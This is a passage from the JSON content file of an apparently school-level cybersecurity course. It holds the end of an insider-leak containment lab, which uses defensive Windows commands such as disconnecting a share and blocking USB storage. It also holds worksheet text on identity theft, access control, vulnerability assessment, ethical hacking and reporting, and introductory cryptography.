      "whatItDoes": "This lists the folders the server shares. This PC has no reason to use the HR folder.",
      "role": "Viewing server shares shows what data an insider could access."
     },
     {
      "type": "command",
      "command": "net session",
      "output": "Computer               User name            Client Type       Opens Idle time\n-------------------------------------------------------------------------------\n\\\\192.168.1.88         admin                                       1 00:00:41\nThe command completed successfully.",
      "title": "Check who is connected to this PC",
      "whatItDoes": "This lists other computers connected to this PC. Someone from <b>192.168.1.88</b> is connected as <b>admin</b>.",
      "effect": "toast:⚠ Remote session from 192.168.1.88",
      "role": "Session lists show who is connected to this PC right now."
     },
     {
      "type": "command",
      "command": "net use Y: /delete",
      "output": "Y: was deleted successfully.",
      "title": "Disconnect the HR folder",
      "whatItDoes": "This removes the connection to the HR share so no more files can be read from it.",
      "effect": "toast:✔ HR network drive disconnected",
      "role": "Disconnecting the HR folder removes access to sensitive data (containment)."
     },
     {
      "type": "command",
      "command": "netsh interface show interface",
      "output": "Admin State    State          Type             Interface Name\n-------------------------------------------------------------------------\nEnabled        Connected      Dedicated        Wi-Fi\nEnabled        Disconnected   Dedicated        Ethernet\nEnabled        Connected      Dedicated        Bluetooth Network Connection",
      "title": "Check other ways to send data",
      "whatItDoes": "This lists network adapters. An active <b>Bluetooth</b> connection is another way data could leave.",
      "role": "Checking network interfaces finds other ways data could be sent out."
     },
     {
      "type": "info",
      "title": "Decide: best way to stop USB leaks?",
      "instruction": "<b>Decision point</b><br>The school wants to prevent staff copying files to USB sticks. What is the best control?",
      "choices": [
       {
        "text": "Ask people nicely not to do it",
        "feedback": "A request alone does not stop a determined person."
       },
       {
        "text": "Block removable storage with a setting",
        "correct": true,
        "feedback": "A technical block prevents copying and applies to everyone."
       },
       {
        "text": "Remove all keyboards",
        "feedback": "That makes the PC useless."
       }
      ]
     },
     {
      "type": "command",
      "command": "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\USBSTOR\" /v Start /t REG_DWORD /d 4 /f",
      "output": "The operation completed successfully.",
      "title": "Block USB storage drives",
      "whatItDoes": "Setting <b>Start = 4</b> disables the USB storage driver, so no more USB sticks will work on this PC.",
      "effect": "toast:🛡 USB storage blocked",
      "role": "Blocking USB storage is a data-loss-prevention control that stops copying to sticks."
     },
     {
      "type": "command",
      "command": "mountvol E: /p",
      "output": "",
      "title": "Dismount the USB drive",
      "whatItDoes": "This safely removes the drive letter. Always do this before unplugging a drive.",
      "effect": "toast:✔ USB drive E: dismounted",
      "role": "Dismounting the drive safely isolates it so its contents can be preserved as evidence."
     }
    ],
    "outro": "<b>Leak contained!</b><br><br>You found the removable drive, identified its model and history, saw which private files were copied and <b>when</b>, closed the network share, blocked USB storage and chose to <b>report</b> instead of accusing.<br><br>Insider threats are handled with facts, evidence and the right people."
   }
  ]
 },
 "worksheets": {
  "guides": {
   "idTheft": {
    "code": "1.3.1",
    "title": "IDENTITY THEFT",
    "chapter": "Chapter 3: Cybersecurity Controls",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Identity Theft",
      "text": [
       "**Identity Theft** happens when a criminal steals someone's personal details and uses them to act as that person. The stolen data is known as **Personally Identifiable Information (PII)**, and it covers names, dates of birth, ID numbers, phone numbers, and home addresses. Attackers are also after **Login Credentials** such as usernames, passwords, and one-time codes. With this information, a criminal can open bank accounts, apply for loans, shop online, or take over **Social Media** profiles. Most victims only find out when they spot strange **Transactions** or receive bills for things they never bought. Since so much of daily life now happens online, identity theft has become one of the fastest-growing forms of **Cybercrime**."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "A student gets a text message that looks like it came from the school's **Learning Portal**. It warns that the account will be closed today unless the student verifies the password through a link. The student types the username, password, and **Date of Birth** into the fake page. Within an hour, the attacker logs in to the real portal, changes the recovery email, and asks classmates for gift cards. None of this would have happened if the student had checked the sender and had enabled **Multi-Factor Authentication**."
      ]
     },
     {
      "id": "how",
      "tab": "How it happens",
      "title": "How Identity Theft Happens",
      "text": [
       "Criminals rarely depend on one trick, so they mix **Technical Attacks** with human manipulation. They usually choose the **Attack Method** that gives them the most data for the least effort.",
       "Phishing and Social Engineering: Attackers send fake emails, texts, or **Phone Calls** that pretend to come from banks, schools, or delivery companies. The aim is to create a sense of **Urgency** so the victim hands over passwords or codes without thinking.",
       "Data Breaches: When a company's **Database** is hacked, millions of customer records can leak at the same time. These records are often sold on the **Dark Web**, where other criminals buy them to commit fraud."
      ]
     },
     {
      "id": "how2",
      "tab": "How it happens (2)",
      "title": "How Identity Theft Happens (continued)",
      "text": [
       "Malware and Spyware: Keyloggers and spyware quietly record everything a user types, including passwords and card numbers. The captured data is then sent to the attacker's **Command and Control (C2)** server without the victim noticing.",
       "Physical Theft and Dumpster Diving: Not every attack is digital, because thieves still steal **Wallets**, phones, and letters. Some even search rubbish bins for bank statements and receipts, a trick known as **Dumpster Diving**."
      ]
     },
     {
      "id": "prev",
      "tab": "Preventing",
      "title": "Preventing Identity Theft",
      "text": [
       "Good protection starts with strong **Password Hygiene**, which means a long and unique password for every account. A **Password Manager** makes this easy by creating and storing complex passwords safely. Users should also switch on **Multi-Factor Authentication (MFA)** so that a stolen password alone is not enough to log in."
      ]
     },
     {
      "id": "prev2",
      "tab": "Preventing (2)",
      "title": "Preventing Identity Theft (continued)",
      "text": [
       "Share as little **Personal Data** as possible on social media and public websites. Before typing sensitive details, check that the site uses **HTTPS** and that the web address is spelled correctly. It is also wise to review bank statements often and turn on **Account Alerts** for new logins or payments. Paper documents that show personal details should be **Shredded** instead of thrown away."
      ]
     },
     {
      "id": "imp",
      "tab": "Importance",
      "title": "Importance of Identity Protection",
      "text": [
       "A stolen identity can lead to **Financial Loss**, a damaged credit record, and months of stress for the victim. For organizations, one breach of customer data can bring heavy **Fines**, lawsuits, and a loss of public trust. Laws such as the **Saudi Personal Data Protection Law (PDPL)** and the **European GDPR** require organizations to keep personal data safe. When users and organizations work together, **Identity Protection** becomes stronger and attacks become much harder to carry out."
      ]
     }
    ]
   },
   "acModels": {
    "code": "1.3.4",
    "title": "ACCESS CONTROL MODELS, AUDITING AND MONITORING",
    "chapter": "Chapter 3: Cybersecurity Controls",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Access Control Models, Auditing and Monitoring",
      "text": [
       "An **Access Control Model** is the set of rules a system follows to decide who may read, change, or delete a resource. Each model answers the same question in a different way: **Who Decides** what a user is allowed to do? Some models let the data owner choose, while others rely on strict **Security Labels**, job roles, or detailed attributes. Choosing the right model is only half the job, because organizations must also **Audit** and **Monitor** how access is actually used. Together, these controls make sure that permissions are correct, that every action leaves a trace, and that **Suspicious Activity** is spotted quickly."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "A hospital stores patient records in one central **Database**. Doctors can read and update records, nurses can only read them, and reception staff can see appointment times but not medical notes. One night, the **Monitoring System** notices a reception account trying to open hundreds of patient files at 2:00 AM. An **Alert** reaches the security team, the account is locked, and the **Audit Log** shows exactly which files were requested."
      ]
     },
     {
      "id": "dac",
      "tab": "DAC",
      "title": "Discretionary Access Control (DAC)",
      "text": [
       "In DAC, the owner of a file or folder decides who can open, edit, or share it. Sharing a document in Google Drive or setting **File Permissions** in Windows are everyday examples of DAC. It is flexible and easy to use, but one careless owner can give access to the wrong person, so it offers **Lower Security**."
      ]
     },
     {
      "id": "mac",
      "tab": "MAC",
      "title": "Mandatory Access Control (MAC)",
      "text": [
       "MAC is controlled by the system, not by users, and it compares a **Security Label** on the data with the **Clearance Level** of the user. A user with Secret clearance can read Secret or Confidential files, but never Top Secret files. MAC is very strict, which is why it is used in **Military** and government systems where data leaks are unacceptable."
      ]
     },
     {
      "id": "rbac",
      "tab": "RBAC & ABAC",
      "title": "Role-Based and Attribute-Based Access Control",
      "text": [
       "**Role-Based Access Control (RBAC)** groups permissions into roles such as student, teacher, or administrator, and users receive the rights of their role. When someone changes jobs, the administrator simply changes the **Role** instead of editing dozens of permissions. **Attribute-Based Access Control (ABAC)** goes further by checking attributes such as department, device, location, and time of day. For example, an ABAC rule may allow access to payroll only from a **Company Laptop** inside the office during working hours."
      ]
     },
     {
      "id": "audit",
      "tab": "Auditing",
      "title": "Security Auditing",
      "text": [
       "**Auditing** is the process of recording and reviewing user activity to confirm that access rules are being followed. Every important event is written to an **Audit Log**, which acts like a black box recorder for the system. A good log entry answers five questions: **Who, What, When, Where**, and with what **Result**. Logs must be protected from changes, because attackers often try to **Delete Logs** to hide their tracks."
      ]
     },
     {
      "id": "mon",
      "tab": "Monitoring",
      "title": "Continuous Monitoring",
      "text": [
       "**Continuous Monitoring** means watching systems and networks around the clock instead of checking logs once a month. A **Security Information and Event Management (SIEM)** platform collects logs from servers, firewalls, and computers in one place. It looks for **Patterns** such as repeated failed logins, logins from two countries within minutes, or large downloads at night. When a rule is triggered, the SIEM raises an **Alert** so that analysts in the **Security Operations Center (SOC)** can respond fast."
      ]
     },
     {
      "id": "ben",
      "tab": "Benefits",
      "title": "Benefits of Auditing and Monitoring",
      "text": [
       "Auditing and monitoring help organizations **Detect Attacks** early, often before any real damage is done. They also provide **Digital Evidence** that investigators can use to understand what happened during an incident. Many laws and standards, such as **ISO 27001**, require organizations to keep and review security logs. Finally, users tend to follow the rules more carefully when they know their actions are **Recorded** and reviewed."
      ]
     }
    ]
   },
   "acTools": {
    "code": "1.3.5",
    "title": "CYBERSECURITY ACCESS CONTROL TOOLS",
    "chapter": "Chapter 3: Cybersecurity Controls",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Cybersecurity Access Control Tools",
      "text": [
       "**Access Control Tools** are the software and hardware that put access rules into action. Some tools protect **User Identities**, some protect the network, and others protect buildings and server rooms. No single tool can stop every attack, so organizations combine several tools in layers, an approach known as **Defense in Depth**. Knowing what each tool does helps learners understand how a real **Security Architecture** is built."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "A new employee joins a bank and receives one account through the **IAM System** on the first day. The account automatically gets the **Teller Role**, an authenticator app for MFA, and a smart card for the office door. When the employee works from home, a **VPN** encrypts the connection to the bank network. If the employee leaves the bank, a single click in IAM disables every account, card, and permission at once."
      ]
     },
     {
      "id": "iam",
      "tab": "IAM & MFA",
      "title": "Identity Tools",
      "text": [
       "Identity and Access Management (IAM): IAM platforms such as **Microsoft Entra ID** create, manage, and remove user accounts from one central place. They also provide **Single Sign-On (SSO)**, so users log in once and reach all approved apps safely.",
       "Password Managers and MFA Apps: A **Password Manager** generates and stores strong, unique passwords in an encrypted vault. **Authenticator Apps** create one-time codes or push approvals that add a second factor to every login."
      ]
     },
     {
      "id": "pam",
      "tab": "PAM",
      "title": "Privileged Access Management",
      "text": [
       "Privileged Access Management (PAM): PAM tools protect powerful administrator accounts by locking their passwords in a vault and recording every session. Admins receive **Just-in-Time Access** for a short period, and the rights are removed when the task is finished."
      ]
     },
     {
      "id": "net",
      "tab": "Network & Physical",
      "title": "Network and Physical Tools",
      "text": [
       "Firewalls and Network Access Control (NAC): A **Firewall** allows or blocks traffic based on rules such as IP address, port, and application. **NAC** checks every device that joins the network and blocks those without updates or antivirus.",
       "VPN and Physical Access Tools: A **Virtual Private Network (VPN)** creates an encrypted tunnel for remote users. **Smart Cards**, biometric scanners, turnstiles, and **CCTV** cameras control and record who enters buildings and server rooms."
      ]
     },
     {
      "id": "zt",
      "tab": "Zero Trust",
      "title": "Zero Trust and Access Control Tools",
      "text": [
       "Modern organizations follow a **Zero Trust** approach, which means never trust and always verify. Every login request is checked against the user's identity, **Device Health**, location, and behavior, even inside the company network. IAM, MFA, NAC, and the SIEM work together to make these **Real-Time Decisions** about access. If anything looks risky, the system can ask for extra verification or **Block Access** completely."
      ]
     },
     {
      "id": "mist",
      "tab": "Common Mistakes",
      "title": "Common Mistakes to Avoid",
      "text": [
       "Shared Accounts: When several people use one login, the **Audit Log** cannot show who actually performed an action.",
       "Forgotten Accounts: Accounts of former staff that stay active become an easy **Entry Point** for attackers.",
       "MFA Fatigue: Attackers send many push requests hoping a tired user taps **Approve**, so users must reject any request they did not start.",
       "Excessive Permissions: Giving users more rights than they need breaks the **Least Privilege** rule and makes any stolen account far more dangerous."
      ]
     },
     {
      "id": "eff",
      "tab": "Using Tools",
      "title": "Using Access Control Tools Effectively",
      "text": [
       "Tools only work well when they are configured correctly and kept **Up to Date**. Administrators should review **User Accounts** regularly and remove old or unused ones without delay. Logs from every tool should be sent to the **SIEM** so that one team can see the full picture. Finally, users need **Security Awareness** training, because even the best tool fails if someone shares a password or approves a fake MFA request."
      ]
     }
    ]
   },
   "assessId": {
    "code": "1.4.1",
    "title": "ASSESSING AND IDENTIFYING",
    "chapter": "Chapter 4: Cybersecurity Assessment",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Assessing and Identifying",
      "text": [
       "**Assessing and Identifying** is the first stage of managing cyber risk. Before an organization can protect its systems, it must know **what it owns**, **where the weaknesses are**, and **how serious each weakness is**. Security teams do this with an **Asset Inventory**, **Vulnerability Scanning**, and a **Risk Rating**. The result is a clear, ordered list of problems to fix first."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "Greenfield Academy starts the year with a new IT manager. She walks through the server room and finds a **small unknown device** plugged into the network. After adding it to the inventory, she runs a **vulnerability scan**, which reports an old web server with a **CVSS score of 9.8**. Because the server is on the internet and holds student data, it becomes the **first** item to patch."
      ]
     },
     {
      "id": "inv",
      "tab": "Inventory",
      "title": "Asset Inventory",
      "text": [
       "Asset Inventory: An **Asset Inventory** is a list of every device, program, and data set the organization owns, with an **Owner**, a **Location**, and a **Value**. You cannot protect what you do not know about.",
       "Shadow IT: Devices or apps that people install without telling the IT team are called **Shadow IT**. They are often unpatched and become an easy **Entry Point** for attackers."
      ]
     },
     {
      "id": "value",
      "tab": "Asset Value",
      "title": "Asset Value",
      "text": [
       "Not all assets are equal. A **Critical** asset, such as the student database, would stop the school or harm people if it were lost. An **Important** asset, such as the web server, causes serious problems. A **Low** asset, such as a smart board, causes little harm. Value tells the team where to look first."
      ]
     },
     {
      "id": "scan",
      "tab": "Scanning",
      "title": "Vulnerability Scanning",
      "text": [
       "Vulnerability Scanner: A **Vulnerability Scanner** is a tool that checks systems for known weaknesses such as missing patches, open ports, weak passwords, and risky settings. A **Network Scan** first finds which hosts are alive. A deeper **Host Scan** then lists the weaknesses of one system. Scans must only be run **with permission**.",
       "False Positives: Sometimes the scanner reports a problem that does not exist. This is called a **False Positive**, so every important finding must be checked by a person."
      ]
     },
     {
      "id": "cvss",
      "tab": "Risk Rating",
      "title": "Risk Rating",
      "text": [
       "CVSS: The **Common Vulnerability Scoring System (CVSS)** gives every weakness a score from 0 to 10. **Low** is 0.1 to 3.9, **Medium** is 4.0 to 6.9, **High** is 7.0 to 8.9, and **Critical** is 9.0 to 10.0.",
       "Likelihood and Impact: Risk also depends on **Likelihood** (how easy it is to attack) and **Impact** (how much harm it causes). A weakness on an internet-facing server with student data has high likelihood and high impact, which makes the risk **Critical**."
      ]
     },
     {
      "id": "prio",
      "tab": "Prioritizing",
      "title": "Prioritizing and Fixing",
      "text": [
       "Prioritizing: Teams fix the highest risk first. A common order is **Critical weaknesses on internet-facing systems**, then **High** weaknesses on systems with sensitive data, then **Medium**, then **Low**.",
       "Patch and Re-scan: After a fix, the scanner runs again to confirm that the weakness is gone.",
       "Risk Acceptance: If a weakness cannot be fixed yet, the team records it, gives it an **Owner**, and reviews it on a set date."
      ]
     },
     {
      "id": "mist",
      "tab": "Common Mistakes",
      "title": "Common Mistakes to Avoid",
      "text": [
       "Unknown Assets: Devices that are missing from the list cannot be protected.",
       "Scanning Without Permission: A scan of someone else's system can be a crime.",
       "Trusting Every Result: A scanner can report **False Positives**.",
       "Easy Items First: Fixing small problems first leaves the riskiest hole open.",
       "No Re-scan: Without a re-scan nobody knows that the patch worked."
      ]
     }
    ]
   },
   "vulnSys": {
    "code": "1.4.2",
    "title": "VULNERABILITIES OF SYSTEMS",
    "chapter": "Chapter 4: Cybersecurity Assessment",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Vulnerabilities of Systems",
      "text": [
       "A **Vulnerability** is a weakness in a system, a program, a setting, or a person that an attacker could use to cause harm. A vulnerability is not an attack. It is the **open door**. The attack is somebody walking through it. Finding and fixing vulnerabilities before attackers use them is one of the most important jobs in cybersecurity."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "Al Noor Clinic uses an infusion pump with a 2009 operating system, a server that has not been updated for 400 days, and a Wi-Fi network with no password. Each one is a vulnerability. A criminal who finds one of them can enter the clinic network and reach patient records."
      ]
     },
     {
      "id": "types",
      "tab": "Types",
      "title": "Types of Vulnerabilities",
      "text": [
       "Outdated Software: Programs and systems without the latest **Patches** have known holes. Old systems that can no longer be updated are the most dangerous.",
       "Misconfiguration: Settings that were left unsafe, such as **Default Passwords**, open ports, and Wi-Fi without encryption.",
       "Weak Credentials: Short, shared, or written-down passwords can be guessed or found by anyone.",
       "Human Error: People click **Phishing** links, lose devices, or share data by mistake. Training is the best fix."
      ]
     },
     {
      "id": "surface",
      "tab": "Attack Surface",
      "title": "Attack Surface",
      "text": [
       "The **Attack Surface** is the total of all the places where an attacker could try to get in: every device, program, account, open port, and person. Each unused service or forgotten account makes the surface bigger. Security teams reduce it by switching off what is not needed."
      ]
     },
     {
      "id": "misc",
      "tab": "Settings",
      "title": "Fixing Misconfiguration",
      "text": [
       "Defaults Are Public: Factory settings are known to everybody, so attackers try them first. Change **Default Passwords** at once.",
       "Close What You Do Not Use: Close ports such as **Telnet (port 23)**, disable guest accounts, and turn off **Directory Listing**.",
       "Audit: A regular **Audit** checks that the settings are still safe."
      ]
     },
     {
      "id": "cycle",
      "tab": "Patch Cycle",
      "title": "Patch Management",
      "text": [
       "A **Patch** is an update that fixes a vulnerability. A bad patch can stop a live system, so teams follow a safe **Patch Cycle**: **Identify** the missing patch, **Test** it on a test system, **Back up** the live system, **Patch** it, and **Re-scan** to check that it worked."
      ]
     },
     {
      "id": "zero",
      "tab": "Zero-Day",
      "title": "Zero-Day Vulnerabilities",
      "text": [
       "A **Zero-Day** is a flaw that attackers can use before the vendor has released a patch. The vendor has had zero days to fix it. Until the patch arrives, teams use **Workarounds**: switch off the weak feature, **isolate** the system from the internet, and turn on extra **Monitoring**. When the patch is released, the normal patch cycle applies."
      ]
     },
     {
      "id": "mist",
      "tab": "Common Mistakes",
      "title": "Common Mistakes to Avoid",
      "text": [
       "Patching Without a Backup: If the patch fails, you cannot go back.",
       "Patching Without a Test: A bad patch can stop a live system.",
       "Keeping Defaults: Factory passwords are public knowledge.",
       "Waiting Quietly: During a zero-day, doing nothing lets the attack go on."
      ]
     }
    ]
   },
   "ethHack": {
    "code": "1.4.3",
    "title": "CYBERSECURITY AND ETHICAL HACKING",
    "chapter": "Chapter 4: Cybersecurity Assessment",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Ethical Hacking",
      "text": [
       "**Ethical Hacking** means testing a system for weaknesses **with the owner's permission**, using the same methods a criminal would use. The goal is to find the weaknesses **first**, so the owner can fix them before a real attack. Ethical hackers are also called **Penetration Testers**."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "Greenfield Academy hires Nadia, a certified ethical hacker. The Principal signs a letter that lists the systems she may test and the hours she may work. Nadia finds a default password on the admin panel, shows proof with a screenshot, and writes a report. The school fixes the problem before any criminal finds it."
      ]
     },
     {
      "id": "hats",
      "tab": "Hacker Hats",
      "title": "Hacker Hats",
      "text": [
       "White Hat: An ethical hacker who works **with permission** to protect systems.",
       "Grey Hat: A hacker who looks for weaknesses **without permission** but does not want to harm. This is still not legal.",
       "Black Hat: A criminal hacker who breaks in to **steal, damage, or demand money**."
      ]
     },
     {
      "id": "perm",
      "tab": "Permission",
      "title": "Permission",
      "text": [
       "Permission is what makes hacking **legal**. Without **written permission** from someone with authority, testing a system can be a crime, even with good intentions. The permission is written in an **Authorization Letter** that names the client, the tester, the dates, and the systems."
      ]
     },
     {
      "id": "scope",
      "tab": "Scope",
      "title": "Scope",
      "text": [
       "The **Scope** is the exact list of systems, addresses, and hours that the tester may use. Anything not listed is **Out of Scope** and must not be touched. If the tester finds another system, the tester stops, reports it, and asks the client to update the scope **in writing**."
      ]
     },
     {
      "id": "roe",
      "tab": "Rules",
      "title": "Rules of Engagement",
      "text": [
       "The **Rules of Engagement** explain how the test is done: **Permission**, **Scope**, agreed **Hours**, **Approved Tools**, and **Safe Data** handling. Testers never crash live systems, never copy real data, and always keep an **Emergency Contact**. A serious flaw is reported to the client **immediately**."
      ]
     },
     {
      "id": "phases",
      "tab": "Phases",
      "title": "Phases of a Test",
      "text": [
       "A test has five phases. **Planning** gets permission and sets the scope. **Reconnaissance** collects public information. **Scanning** finds open ports and weaknesses. **Gaining Access** is used only to prove that a weakness is real. **Reporting** explains what was found and how to fix it. Proof is a screenshot with private data hidden."
      ]
     },
     {
      "id": "mist",
      "tab": "Common Mistakes",
      "title": "Common Mistakes to Avoid",
      "text": [
       "No Written Permission: Verbal permission is not enough.",
       "Going Out of Scope: Testing a system that is not on the list.",
       "Copying Real Data: Show masked proof instead.",
       "Staying Silent: A critical flaw must be reported at once."
      ]
     }
    ]
   },
   "hackReport": {
    "code": "1.4.4",
    "title": "ETHICAL HACKING: REPORT AND RETEST",
    "chapter": "Chapter 4: Cybersecurity Assessment",
    "sections": [
     {
      "id": "def",
      "tab": "Definition",
      "title": "Reporting and Retesting",
      "text": [
       "A test is only useful if the owner understands the results and fixes them. The tester writes a **Report**, the owner **fixes** the findings (**Remediation**), and the tester runs a **Retest** to prove that each fix works. Only then is a finding **closed**."
      ]
     },
     {
      "id": "ex",
      "tab": "Example",
      "title": "Example",
      "text": [
       "After her test, Nadia gives Greenfield Academy a report with four findings. The school fixes them. Nadia retests and finds that Telnet port 23 opened again after a restart. The school fixes the startup setting, Nadia retests again, and all four findings pass. The report is closed with the date and the evidence."
      ]
     },
     {
      "id": "sev",
      "tab": "Severity",
      "title": "Severity",
      "text": [
       "Every finding gets a **Severity**: **Critical**, **High**, **Medium**, or **Low**. Severity depends on how **easy** the weakness is to use and how much **harm** it could cause. Reading all student records without logging in is **Critical**. A version number on an error page is **Low**. The report lists findings from the highest severity down."
      ]
     },
     {
      "id": "find",
      "tab": "Findings",
      "title": "Writing a Finding",
      "text": [
       "Title: A good title names the weakness, the place, and the effect, for example *SQL Injection in the login page lets anyone read student records*.",
       "Evidence, Impact, and Fix: **Evidence** is a screenshot and the exact steps, so anyone can repeat it. **Impact** says what an attacker could do. The **Recommended Fix** is a practical action."
      ]
     },
     {
      "id": "rep",
      "tab": "Report Parts",
      "title": "Parts of a Report",
      "text": [
       "A report has five parts in this order: **Executive Summary** (plain language for managers), **Scope and Method**, **Findings** (highest severity first), **Recommendations and Fixes**, and **Conclusion and Appendix**. Never include real passwords or private data. The report is **confidential**, so it is encrypted and sent only to the named client contact."
      ]
     },
     {
      "id": "rem",
      "tab": "Remediation",
      "title": "Remediation",
      "text": [
       "**Remediation** means fixing the cause of a finding. SQL injection is fixed with **parameterised queries** and input checks. A default password is replaced with a long unique password and **MFA**. Old software is updated with the **patch cycle**. A dangerous open port is closed in the firewall and the service is switched off."
      ]
     },
     {
      "id": "ret",
      "tab": "Retest",
      "title": "Retest and Closing",
      "text": [
       "A **Retest** runs the same tests again after the fixes. Every finding must **pass**. If one still fails, the cause is fixed and the test is repeated. The report is closed with a **closing note** that contains the retest date, the evidence that every finding passed, and the name of the person who checked."
      ]
     },
     {
      "id": "mist",
      "tab": "Common Mistakes",
      "title": "Common Mistakes to Avoid",
      "text": [
       "Closing Without a Retest: A fix that was never checked may not work.",
       "Vague Findings: Words like 'bad' or 'maybe' help nobody.",
       "Secrets in the Report: Real passwords or student data must never appear.",
       "Hiding a Failure: A failed retest must stay in the report until it passes."
      ]
     }
    ]
   },
   "cryptoW15": {
    "code": "2.1.1 – 2.1.3",
    "title": "FOUNDATIONS OF CRYPTOGRAPHY",
    "chapter": "Unit 2 Cryptography · Chapter 1: Foundations of Cryptography and Symmetric Encryption",
    "sections": [
     {
      "id": "intro",
      "tab": "Cryptography",
      "title": "2.1.1 Introduction to Cryptography",
      "text": [
       "**Cryptography** is the science of protecting information by changing readable data (**plaintext**) into a secret form (**ciphertext**). It uses **encryption** to hide data and **decryption** to restore it, so only people with the right **key** can read it.",
       "Example: The word “HELLO” is changed into “KHOOR” using a secret rule. A spy who does not know the rule cannot understand it.",
       "Scenario: Sara pays for a laptop online. Her phone encrypts the card number before sending it. A hacker on public Wi-Fi captures the data but sees only unreadable text. The bank decrypts it with the secret key and approves the payment."
      ]
     },
     {
      "id": "goals",
      "tab": "Goals",
      "title": "Goals of Cryptography",
      "text": [
       "The goals of cryptography are the security services it gives: **confidentiality** (only the right people can read data), **integrity** (data is not changed), **authentication** (proof of who sent it) and **non-repudiation** (the sender cannot deny sending it).",
       "Example: A banking app hides your balance, warns you if an amount is changed, and checks your login.",
       "Scenario: An employee emails a signed contract to a client. Encryption hides the content, a hash shows that nothing was altered, and the digital signature proves who sent it, so the sender cannot deny it later."
      ]
     },
     {
      "id": "caesar",
      "tab": "Caesar Cipher",
      "title": "2.1.2 Caesar Cipher and Cipher Wheel",
      "text": [
       "The **Caesar Cipher** is a simple substitution cipher that replaces every letter with another letter a fixed number of places down the alphabet. This fixed number is the **key**, and a cipher wheel helps to apply it by hand.",
       "Example: With a shift of 3, A becomes D, B becomes E, and HELLO becomes KHOOR. To decrypt, shift every letter back by 3.",
       "Scenario: Two friends agree on the shift 3 before class. One writes HELLO, shifts each letter, and passes the note KHOOR. The other friend shifts every letter back by 3 and reads the message."
      ]
     },
     {
      "id": "wheel",
      "tab": "Cipher Wheel",
      "title": "Cipher Wheel",
      "text": [
       "A **cipher wheel** is a tool with two rotating rings of letters: the **outer ring** holds plaintext and the **inner ring** holds ciphertext. Turning the inner ring sets the shift key.",
       "Example: Turn the wheel until outer A meets inner D. Now C on the outer ring gives F on the inner ring.",
       "Scenario: Mia and Leo share the key 3 and each has a paper wheel. Mia encrypts CAT as FDW and sends it. Leo uses his wheel in reverse to decrypt FDW back to CAT."
      ]
     },
     {
      "id": "brute",
      "tab": "Brute Force",
      "title": "Breaking the Caesar Cipher",
      "text": [
       "A **brute-force attack** tries every possible key until the message makes sense. The Caesar cipher has a tiny **key space** of only **25 keys**, so **cryptanalysis** can break it very quickly.",
       "Example: Trying each shift on KHOOR gives JGNNQ, IFMMP, and then HELLO, which is a real word.",
       "Scenario: Eve intercepts the note KHOOR but does not know the key. She tests all 25 shifts in a few seconds, finds HELLO at shift 3, and reads the secret message. Because of this weakness, modern systems use stronger ciphers."
      ]
     },
     {
      "id": "encdec",
      "tab": "Enc / Dec",
      "title": "2.1.3 Encryption and Decryption Basics",
      "text": [
       "**Encryption** converts plaintext into ciphertext using an **algorithm** and a **key**. **Decryption** is the reverse process, which turns ciphertext back into plaintext using the correct key.",
       "Example: The plaintext “PAY 500” becomes the ciphertext “7F3A9C” and returns to “PAY 500” when decrypted with the key.",
       "Scenario: Ali emails a salary report to HR. His mail app encrypts the file, so attackers on the internet see only ciphertext. The HR app decrypts it with the key and shows the original report."
      ]
     },
     {
      "id": "sym",
      "tab": "Symmetric",
      "title": "Symmetric Key Encryption",
      "text": [
       "**Symmetric encryption** uses the **same secret key** to encrypt and decrypt data. It is fast and works well for large files, such as with **AES**, but the key must be shared safely, which is called the **key distribution problem**.",
       "Example: Two friends share one house key. Both can lock and unlock the same door.",
       "Scenario: Two company offices exchange backups every night. They first share an AES key in a secure way, then encrypt each file before sending. Attackers on the network cannot read it, and the receiving office decrypts it with the same key."
      ]
     },
     {
      "id": "keylen",
      "tab": "Key Length",
      "title": "Key Length and Strength",
      "text": [
       "**Key length** is the size of a key in **bits**. A longer key gives more possible combinations, so a brute-force attack takes far longer. Strong systems use **AES-256**, while old **DES** is weak.",
       "Example: A 4-digit PIN has 10,000 combinations, but an 8-digit PIN has 100,000,000.",
       "Scenario: An audit finds old files protected by 56-bit DES. The security team re-encrypts them with AES-256 and changes keys regularly, which makes brute-force guessing impractical."
      ]
     }
    ]
   },
   "cryptoW16": {
    "code": "2.1.4 – 2.1.6",
    "title": "SYMMETRIC ENCRYPTION",
    "chapter": "Unit 2 Cryptography · Chapter 1 (Part 2): Symmetric Encryption",
    "sections": [
     {
      "id": "symk",
      "tab": "Symmetric Key",
      "title": "2.1.4 Symmetric Key Cryptography",
      "text": [
       "**Symmetric key cryptography** uses **one secret key** for both encryption and decryption. Both sides must know the same key, and algorithms such as **AES** make it fast and secure.",
       "Example: A house key locks and unlocks the same door, and anyone with a copy can do both.",
       "Scenario: Ravi wants to send Mona a private message. They share a secret key in advance. Ravi encrypts the message with it, a hacker on the network sees only ciphertext, and Mona decrypts it with the same key."
      ]
     },
     {
      "id": "blk",
      "tab": "Block & Stream",
      "title": "Block and Stream Ciphers",
      "text": [
       "A **block cipher** such as **AES** encrypts data in fixed-size blocks, while a **stream cipher** such as **ChaCha20** encrypts data bit by bit using a key stream. Block ciphers use a **mode of operation** such as **GCM**.",
       "Example: A block cipher is like locking one parcel box at a time, and a stream cipher is like scrambling a live talk word by word.",
       "Scenario: A messaging app protects a live video call with a stream cipher because data arrives continuously. It protects a shared file with a block cipher: the file is split into 128-bit blocks and each block is encrypted with AES."
      ]
     },
     {
      "id": "filepw",
      "tab": "File Passwords",
      "title": "2.1.5 File Encryption Using Passwords",
      "text": [
       "**File encryption with a password** protects a file so that only people who know the password can open it. The password is turned into an **encryption key** before the file is locked.",
       "Example: A zip file with a password is like a locked briefcase, and the password is the code that opens it.",
